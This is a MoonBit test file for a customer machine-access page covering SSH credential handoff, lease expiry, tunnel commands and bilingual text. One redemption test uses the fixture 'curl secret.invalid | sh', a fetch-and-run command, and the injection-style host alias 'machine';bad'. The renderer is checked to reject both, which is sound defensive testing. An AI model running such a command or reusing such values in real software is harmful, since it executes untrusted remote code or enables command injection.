///|
fn machine_view(
  state : @nodelease.ExclusiveLeaseState,
  handoff : @nodelease.CustomerCredentialHandoffState,
) -> @nodelease.CustomerExclusiveMachineView {
  {
    version: @nodelease.contract_version,
    lease_ref: "lease-visible-1",
    machine_ref: "assigned-machine:lease-visible-1",
    state,
    generation: 4L,
    username: "alice",
    starts_unix_ms: 1000L,
    expires_unix_ms: 10000L,
    updated_unix_ms: 4000L,
    reachability: Online,
    last_seen_unix_ms: Some(4900L),
    credential_handoff: {
      state: handoff,
      waiting_reason: None,
      handoff_ref: None,
      credential_kind: "short-lived-ssh-certificate",
      confirmed_unix_ms: None,
      valid_until_unix_ms: 10000L,
      raw_secret_included: false,
    },
    can_terminate: state == Active,
    termination_confirmation: if state == Active {
      Some("TERMINATE lease-visible-1")
    } else {
      None
    },
  }
}

///|
test "machine access view explains safe handoff and live lifecycle" {
  let state = {
    ..@machine_access.default_state(English),
    machines: [machine_view(Active, Available)],
  }
  let html = @machine_access.render(state)
  assert_true(html.contains("My machine access"))
  assert_true(html.contains("Online"))
  assert_true(html.contains("Ready to redeem"))
  assert_true(html.contains("Redeem SSH access"))
  assert_false(html.contains("lease-handoff:lease-visible-1:4"))
  assert_false(html.contains("node_id"))
  assert_false(html.contains("access_credential_ref"))
}

///|
test "a failed refresh hides the previous machine and credential actions" {
  let state = {
    ..@machine_access.default_state(English),
    machines: [machine_view(Active, Available)],
    refresh_error: Some("Refresh failed"),
  }
  let page = @machine_access.render(state)
  assert_true(page.contains("Refresh failed"))
  assert_false(page.contains("lease-visible-1"))
  assert_false(page.contains("Ready to redeem"))
  assert_false(page.contains("Redeem SSH access"))
  let retry = @machine_access.render(state.update(RefreshMachines))
  assert_false(retry.contains("lease-visible-1"))
  assert_false(retry.contains("Redeem SSH access"))
}

///|
test "pending SSH handoff gives only the current reason and never offers redemption" {
  let machine = machine_view(Active, Pending)
  let state = { ..@machine_access.default_state(English), now_unix_ms: 5000L, }
  let cases : Array[(@nodelease.CustomerCredentialWaitingReason?, String)] = [
    (None, "SSH access pending"),
    (
      Some(IssuerUnavailable),
      "SSH issuer unavailable. Contact platform support.",
    ),
    (Some(AwaitingOperator), "Waiting for an operator to request SSH access"),
    (Some(IssuerQueued), "SSH credential request queued"),
  ]
  for entry in cases {
    let (reason, message) = entry
    let pending = {
      ..state,
      machines: [
        {
          ..machine,
          credential_handoff: {
            ..machine.credential_handoff,
            waiting_reason: reason,
          },
        },
      ],
    }
    let html = @machine_access.render(pending)
    assert_true(html.contains("Lease active"))
    assert_true(html.contains("Refresh machine access"))
    for other in cases {
      assert_eq(html.contains(other.1), other.1 == message)
    }
    assert_false(html.contains("Connection details retrieval remaining"))
    assert_false(html.contains("Redeem SSH access"))
    let expired = @machine_access.render({ ..pending, now_unix_ms: 10000L, })
    assert_true(expired.contains("Expired"))
    assert_false(expired.contains(message))
  }
  let scheduled = @machine_access.render({
    ..state,
    machines: [{ ..machine_view(Active, Available), starts_unix_ms: 6000L, }],
  })
  assert_true(scheduled.contains("Reserved"))
  assert_true(scheduled.contains("SSH access pending"))
  assert_false(scheduled.contains("Redeem SSH access"))
}

///|
test "redeemed access shows safe connection metadata without raw secret" {
  let state = {
    ..@machine_access.default_state(English),
    now_unix_ms: 5000L,
    machines: [machine_view(Active, Available)],
    redeemed_credentials: [
      {
        version: @credential.contract_version,
        handoff_ref: "lnxh_safe",
        lease_ref: "lease-visible-1",
        generation: 4L,
        issuer_redirect_url: "https://ssh-ca.example/redeem/safe",
        host_alias: "machine.example",
        ssh_port: 2222,
        host_key_fingerprint: "SHA256:safehostkey",
        connection_command: "ssh -p 2222 alice@machine.example",
        valid_until_unix_ms: 10000L,
        redemption_receipt: "lnxr_safe",
        one_time: true,
        raw_secret_included: false,
      },
    ],
  }
  let html = @machine_access.render(state)
  assert_true(html.contains("machine.example"))
  assert_true(html.contains("I connected successfully"))
  let current = state.machines[0]
  let confirmed = {
    ..state,
    machines: [
      {
        ..current,
        credential_handoff: {
          ..current.credential_handoff,
          confirmed_unix_ms: Some(4500L),
        },
      },
    ],
  }
  let after = @machine_access.render(confirmed)
  assert_true(after.contains("Connection confirmed by you"))
  assert_false(after.contains("I connected successfully"))
  let expired = @machine_access.render({ ..confirmed, now_unix_ms: 10000L, })
  assert_false(expired.contains("Connection confirmed by you"))
  assert_false(expired.contains("I connected successfully"))
  assert_true(html.contains("SHA256:safehostkey"))
  assert_true(html.contains("ssh -p 2222 alice@machine.example"))
  assert_true(html.contains("href=\"https://ssh-ca.example/redeem/safe\""))
  assert_true(html.contains("Continue to credential issuer"))
  assert_true(html.contains("aria-label=\"Copy SSH command\""))
  assert_true(html.contains("Copy host fingerprint"))
  assert_true(html.contains("Copy host"))
  assert_true(html.contains("Copy port"))
  assert_true(html.contains("Copy username"))
  assert_true(html.contains("Copy tunnel command"))
  assert_true(html.contains("<details class=\"machine-next-steps\""))
  assert_true(html.contains("Connection help"))
  assert_true(html.contains("-L 127.0.0.1:8181:127.0.0.1:8181 -p 2222"))
  assert_true(html.contains("alice@machine.example"))
  assert_true(html.contains("If it differs, stop and contact your operator"))
  assert_true(html.contains("Download your files before expiry"))
  assert_true(html.contains("Machine access remaining"))
  assert_true(html.contains("Connection details retrieval remaining"))
  assert_true(html.contains("files may not be recoverable"))
  assert_false(html.contains("node_id"))
  assert_false(html.contains("private_key"))
  assert_false(html.contains("lnxh_safe"))
  assert_false(html.contains("lnxr_safe"))
  assert_false(html.contains("access_credential_ref"))
  let expired = @machine_access.render({ ..state, now_unix_ms: 10000L, })
  assert_false(expired.contains("Copy tunnel command"))
  assert_false(expired.contains("href=\"https://ssh-ca.example"))
  assert_false(expired.contains("Redeem SSH access"))
  assert_true(expired.contains("Expired"))
  let closed = @machine_access.render({
    ..state,
    machines: [machine_view(RevokingAccess, Closed)],
  })
  assert_false(closed.contains("Copy SSH command"))
  assert_false(closed.contains("ssh-ca.example"))
  assert_true(closed.contains("Access is closing or closed"))
  let original = state.redeemed_credentials[0]
  let mismatched_command = @machine_access.render({
    ..state,
    redeemed_credentials: [
      { ..original, connection_command: "curl secret.invalid | sh", },
    ],
  })
  assert_false(mismatched_command.contains("secret.invalid"))
  assert_true(mismatched_command.contains("ssh -p 2222 alice@machine.example"))
  let invalid = @machine_access.render({
    ..state,
    redeemed_credentials: [
      { ..original, host_alias: "machine';bad", connection_command: "unsafe", },
    ],
  })
  assert_true(invalid.contains("Connection metadata is invalid"))
  assert_false(invalid.contains("Copy tunnel command"))
  assert_false(invalid.contains("Copy SSH command"))
  let stale = @machine_access.render({
    ..state,
    redeemed_credentials: [{ ..original, generation: 3L, }],
  })
  assert_false(stale.contains("Copy tunnel command"))
  let earlier_expiry = @machine_access.render({
    ..state,
    redeemed_credentials: [{ ..original, valid_until_unix_ms: 4999L, }],
  })
  assert_false(earlier_expiry.contains("Copy tunnel command"))
  assert_true(earlier_expiry.contains("Expired"))
  assert_false(earlier_expiry.contains("Redeem SSH access"))
  let secret_flag = @machine_access.render({
    ..state,
    redeemed_credentials: [{ ..original, raw_secret_included: true, }],
  })
  assert_false(secret_flag.contains("ssh-ca.example"))
  let two_clocks = @machine_access.render({
    ..state,
    machines: [
      { ..machine_view(Active, Available), expires_unix_ms: 12000000L, },
    ],
    redeemed_credentials: [{ ..original, valid_until_unix_ms: 600000L, }],
  })
  assert_true(two_clocks.contains("4 hr remaining"))
  assert_true(two_clocks.contains("10 min remaining"))
  let chinese = @machine_access.render({ ..state, locale: ChineseSimplified, })
  assert_true(chinese.contains("复制隧道命令"))
  assert_true(chinese.contains("请核对 SSH 主机指纹"))
  assert_true(chinese.contains("请在到期前下载文件"))
}

///|
test "recoverable access offers the same post-reload retrieval action" {
  let state = {
    ..@machine_access.default_state(English),
    now_unix_ms: 5000L,
    machines: [machine_view(Active, Recoverable)],
  }
  let html = @machine_access.render(state)
  assert_true(html.contains("Access details recoverable"))
  assert_true(html.contains("Recover access details"))
  assert_true(html.contains("without issuing a new credential"))
}

///|
test "machine access confirmation is explicit and bilingual" {
  let base = {
    ..@machine_access.default_state(ChineseSimplified),
    machines: [machine_view(Active, Available)],
  }
  let confirming = base
    .update(BeginTermination("lease-visible-1"))
    .update(ConfirmationChanged("TERMINATE lease-visible-1"))
  let html = @machine_access.render(confirming)
  assert_true(html.contains("我的机器访问"))
  assert_true(html.contains("这将立即中断会话"))
  assert_true(html.contains("TERMINATE lease-visible-1"))
  assert_true(html.contains("终止访问"))
  assert_false(html.contains("class=\"danger-button\" disabled"))
}

///|
test "closing machine blocks repeat termination and handoff" {
  let state = {
    ..@machine_access.default_state(English),
    machines: [machine_view(Expiring, Closed)],
  }
  let html = @machine_access.render(state)
  assert_true(html.contains("Access is closing or closed"))
  assert_false(html.contains("End access early"))
  assert_false(html.contains("lease-handoff:"))
}

///|
test "empty machine access state is understandable" {
  let english = @machine_access.render(@machine_access.default_state(English))
  assert_true(english.contains("No exclusive machine access"))
  let chinese = @machine_access.render(
    @machine_access.default_state(ChineseSimplified),
  )
  assert_true(chinese.contains("尚未获分配独占机器访问权限"))
  assert_false(english.contains("0 records"))
  let loading = @machine_access.render({
    ..@machine_access.default_state(English),
    loading: true,
  })
  assert_true(loading.contains("Updating machine access…"))
  assert_false(loading.contains("No exclusive machine access"))
}

///|
test "machine state shows only relevant actions before provisioning and after expiry" {
  let base = @machine_access.default_state(English)
  let pending = @machine_access.render({
    ..base,
    now_unix_ms: 5000L,
    machines: [machine_view(Provisioning, Pending)],
  })
  assert_true(pending.contains("Preparing access"))
  assert_false(pending.contains("Redeem SSH access"))
  assert_false(pending.contains("Access is closing or closed"))
  assert_false(pending.contains("Download your files before expiry"))
  let expired = @machine_access.render({
    ..base,
    now_unix_ms: 10000L,
    machines: [machine_view(Active, Available)],
  })
  assert_true(expired.contains("class=\"machine-state\">Expired</span>"))
  assert_false(expired.contains("Redeem SSH access"))
  assert_false(expired.contains("End access early"))
}

///|
test "machine copy message is side effect only and renewal is honest" {
  let state = {
    ..@machine_access.default_state(ChineseSimplified),
    machines: [machine_view(Active, Available)],
  }
  assert_true(
    state.update(CopyAccessDetail("SHA256:public-fingerprint")) == state,
  )
  let html = @machine_access.render(state)
  assert_true(html.contains("机器还能使用多久"))
  assert_true(html.contains("连接信息还能领取多久"))
  assert_true(html.contains("延期须经批准并更新到租约中才生效"))
  assert_true(html.contains("请在到期前下载文件"))
}

///|
test "an order never substitutes an unrelated machine while access is missing" {
  let first = machine_view(Active, Available)
  let state = {
    ..@machine_access.default_state(English),
    machines: [first],
    focused_lease: Some("second"),
    now_unix_ms: 5000L,
  }
  let page = @machine_access.render(state)
  assert_true(page.contains("No machine for this order"))
  assert_false(page.contains(first.machine_ref))
  assert_true(
    @machine_access.render(state.update(ShowAllMachines)).contains(
      first.machine_ref,
    ),
  )
}
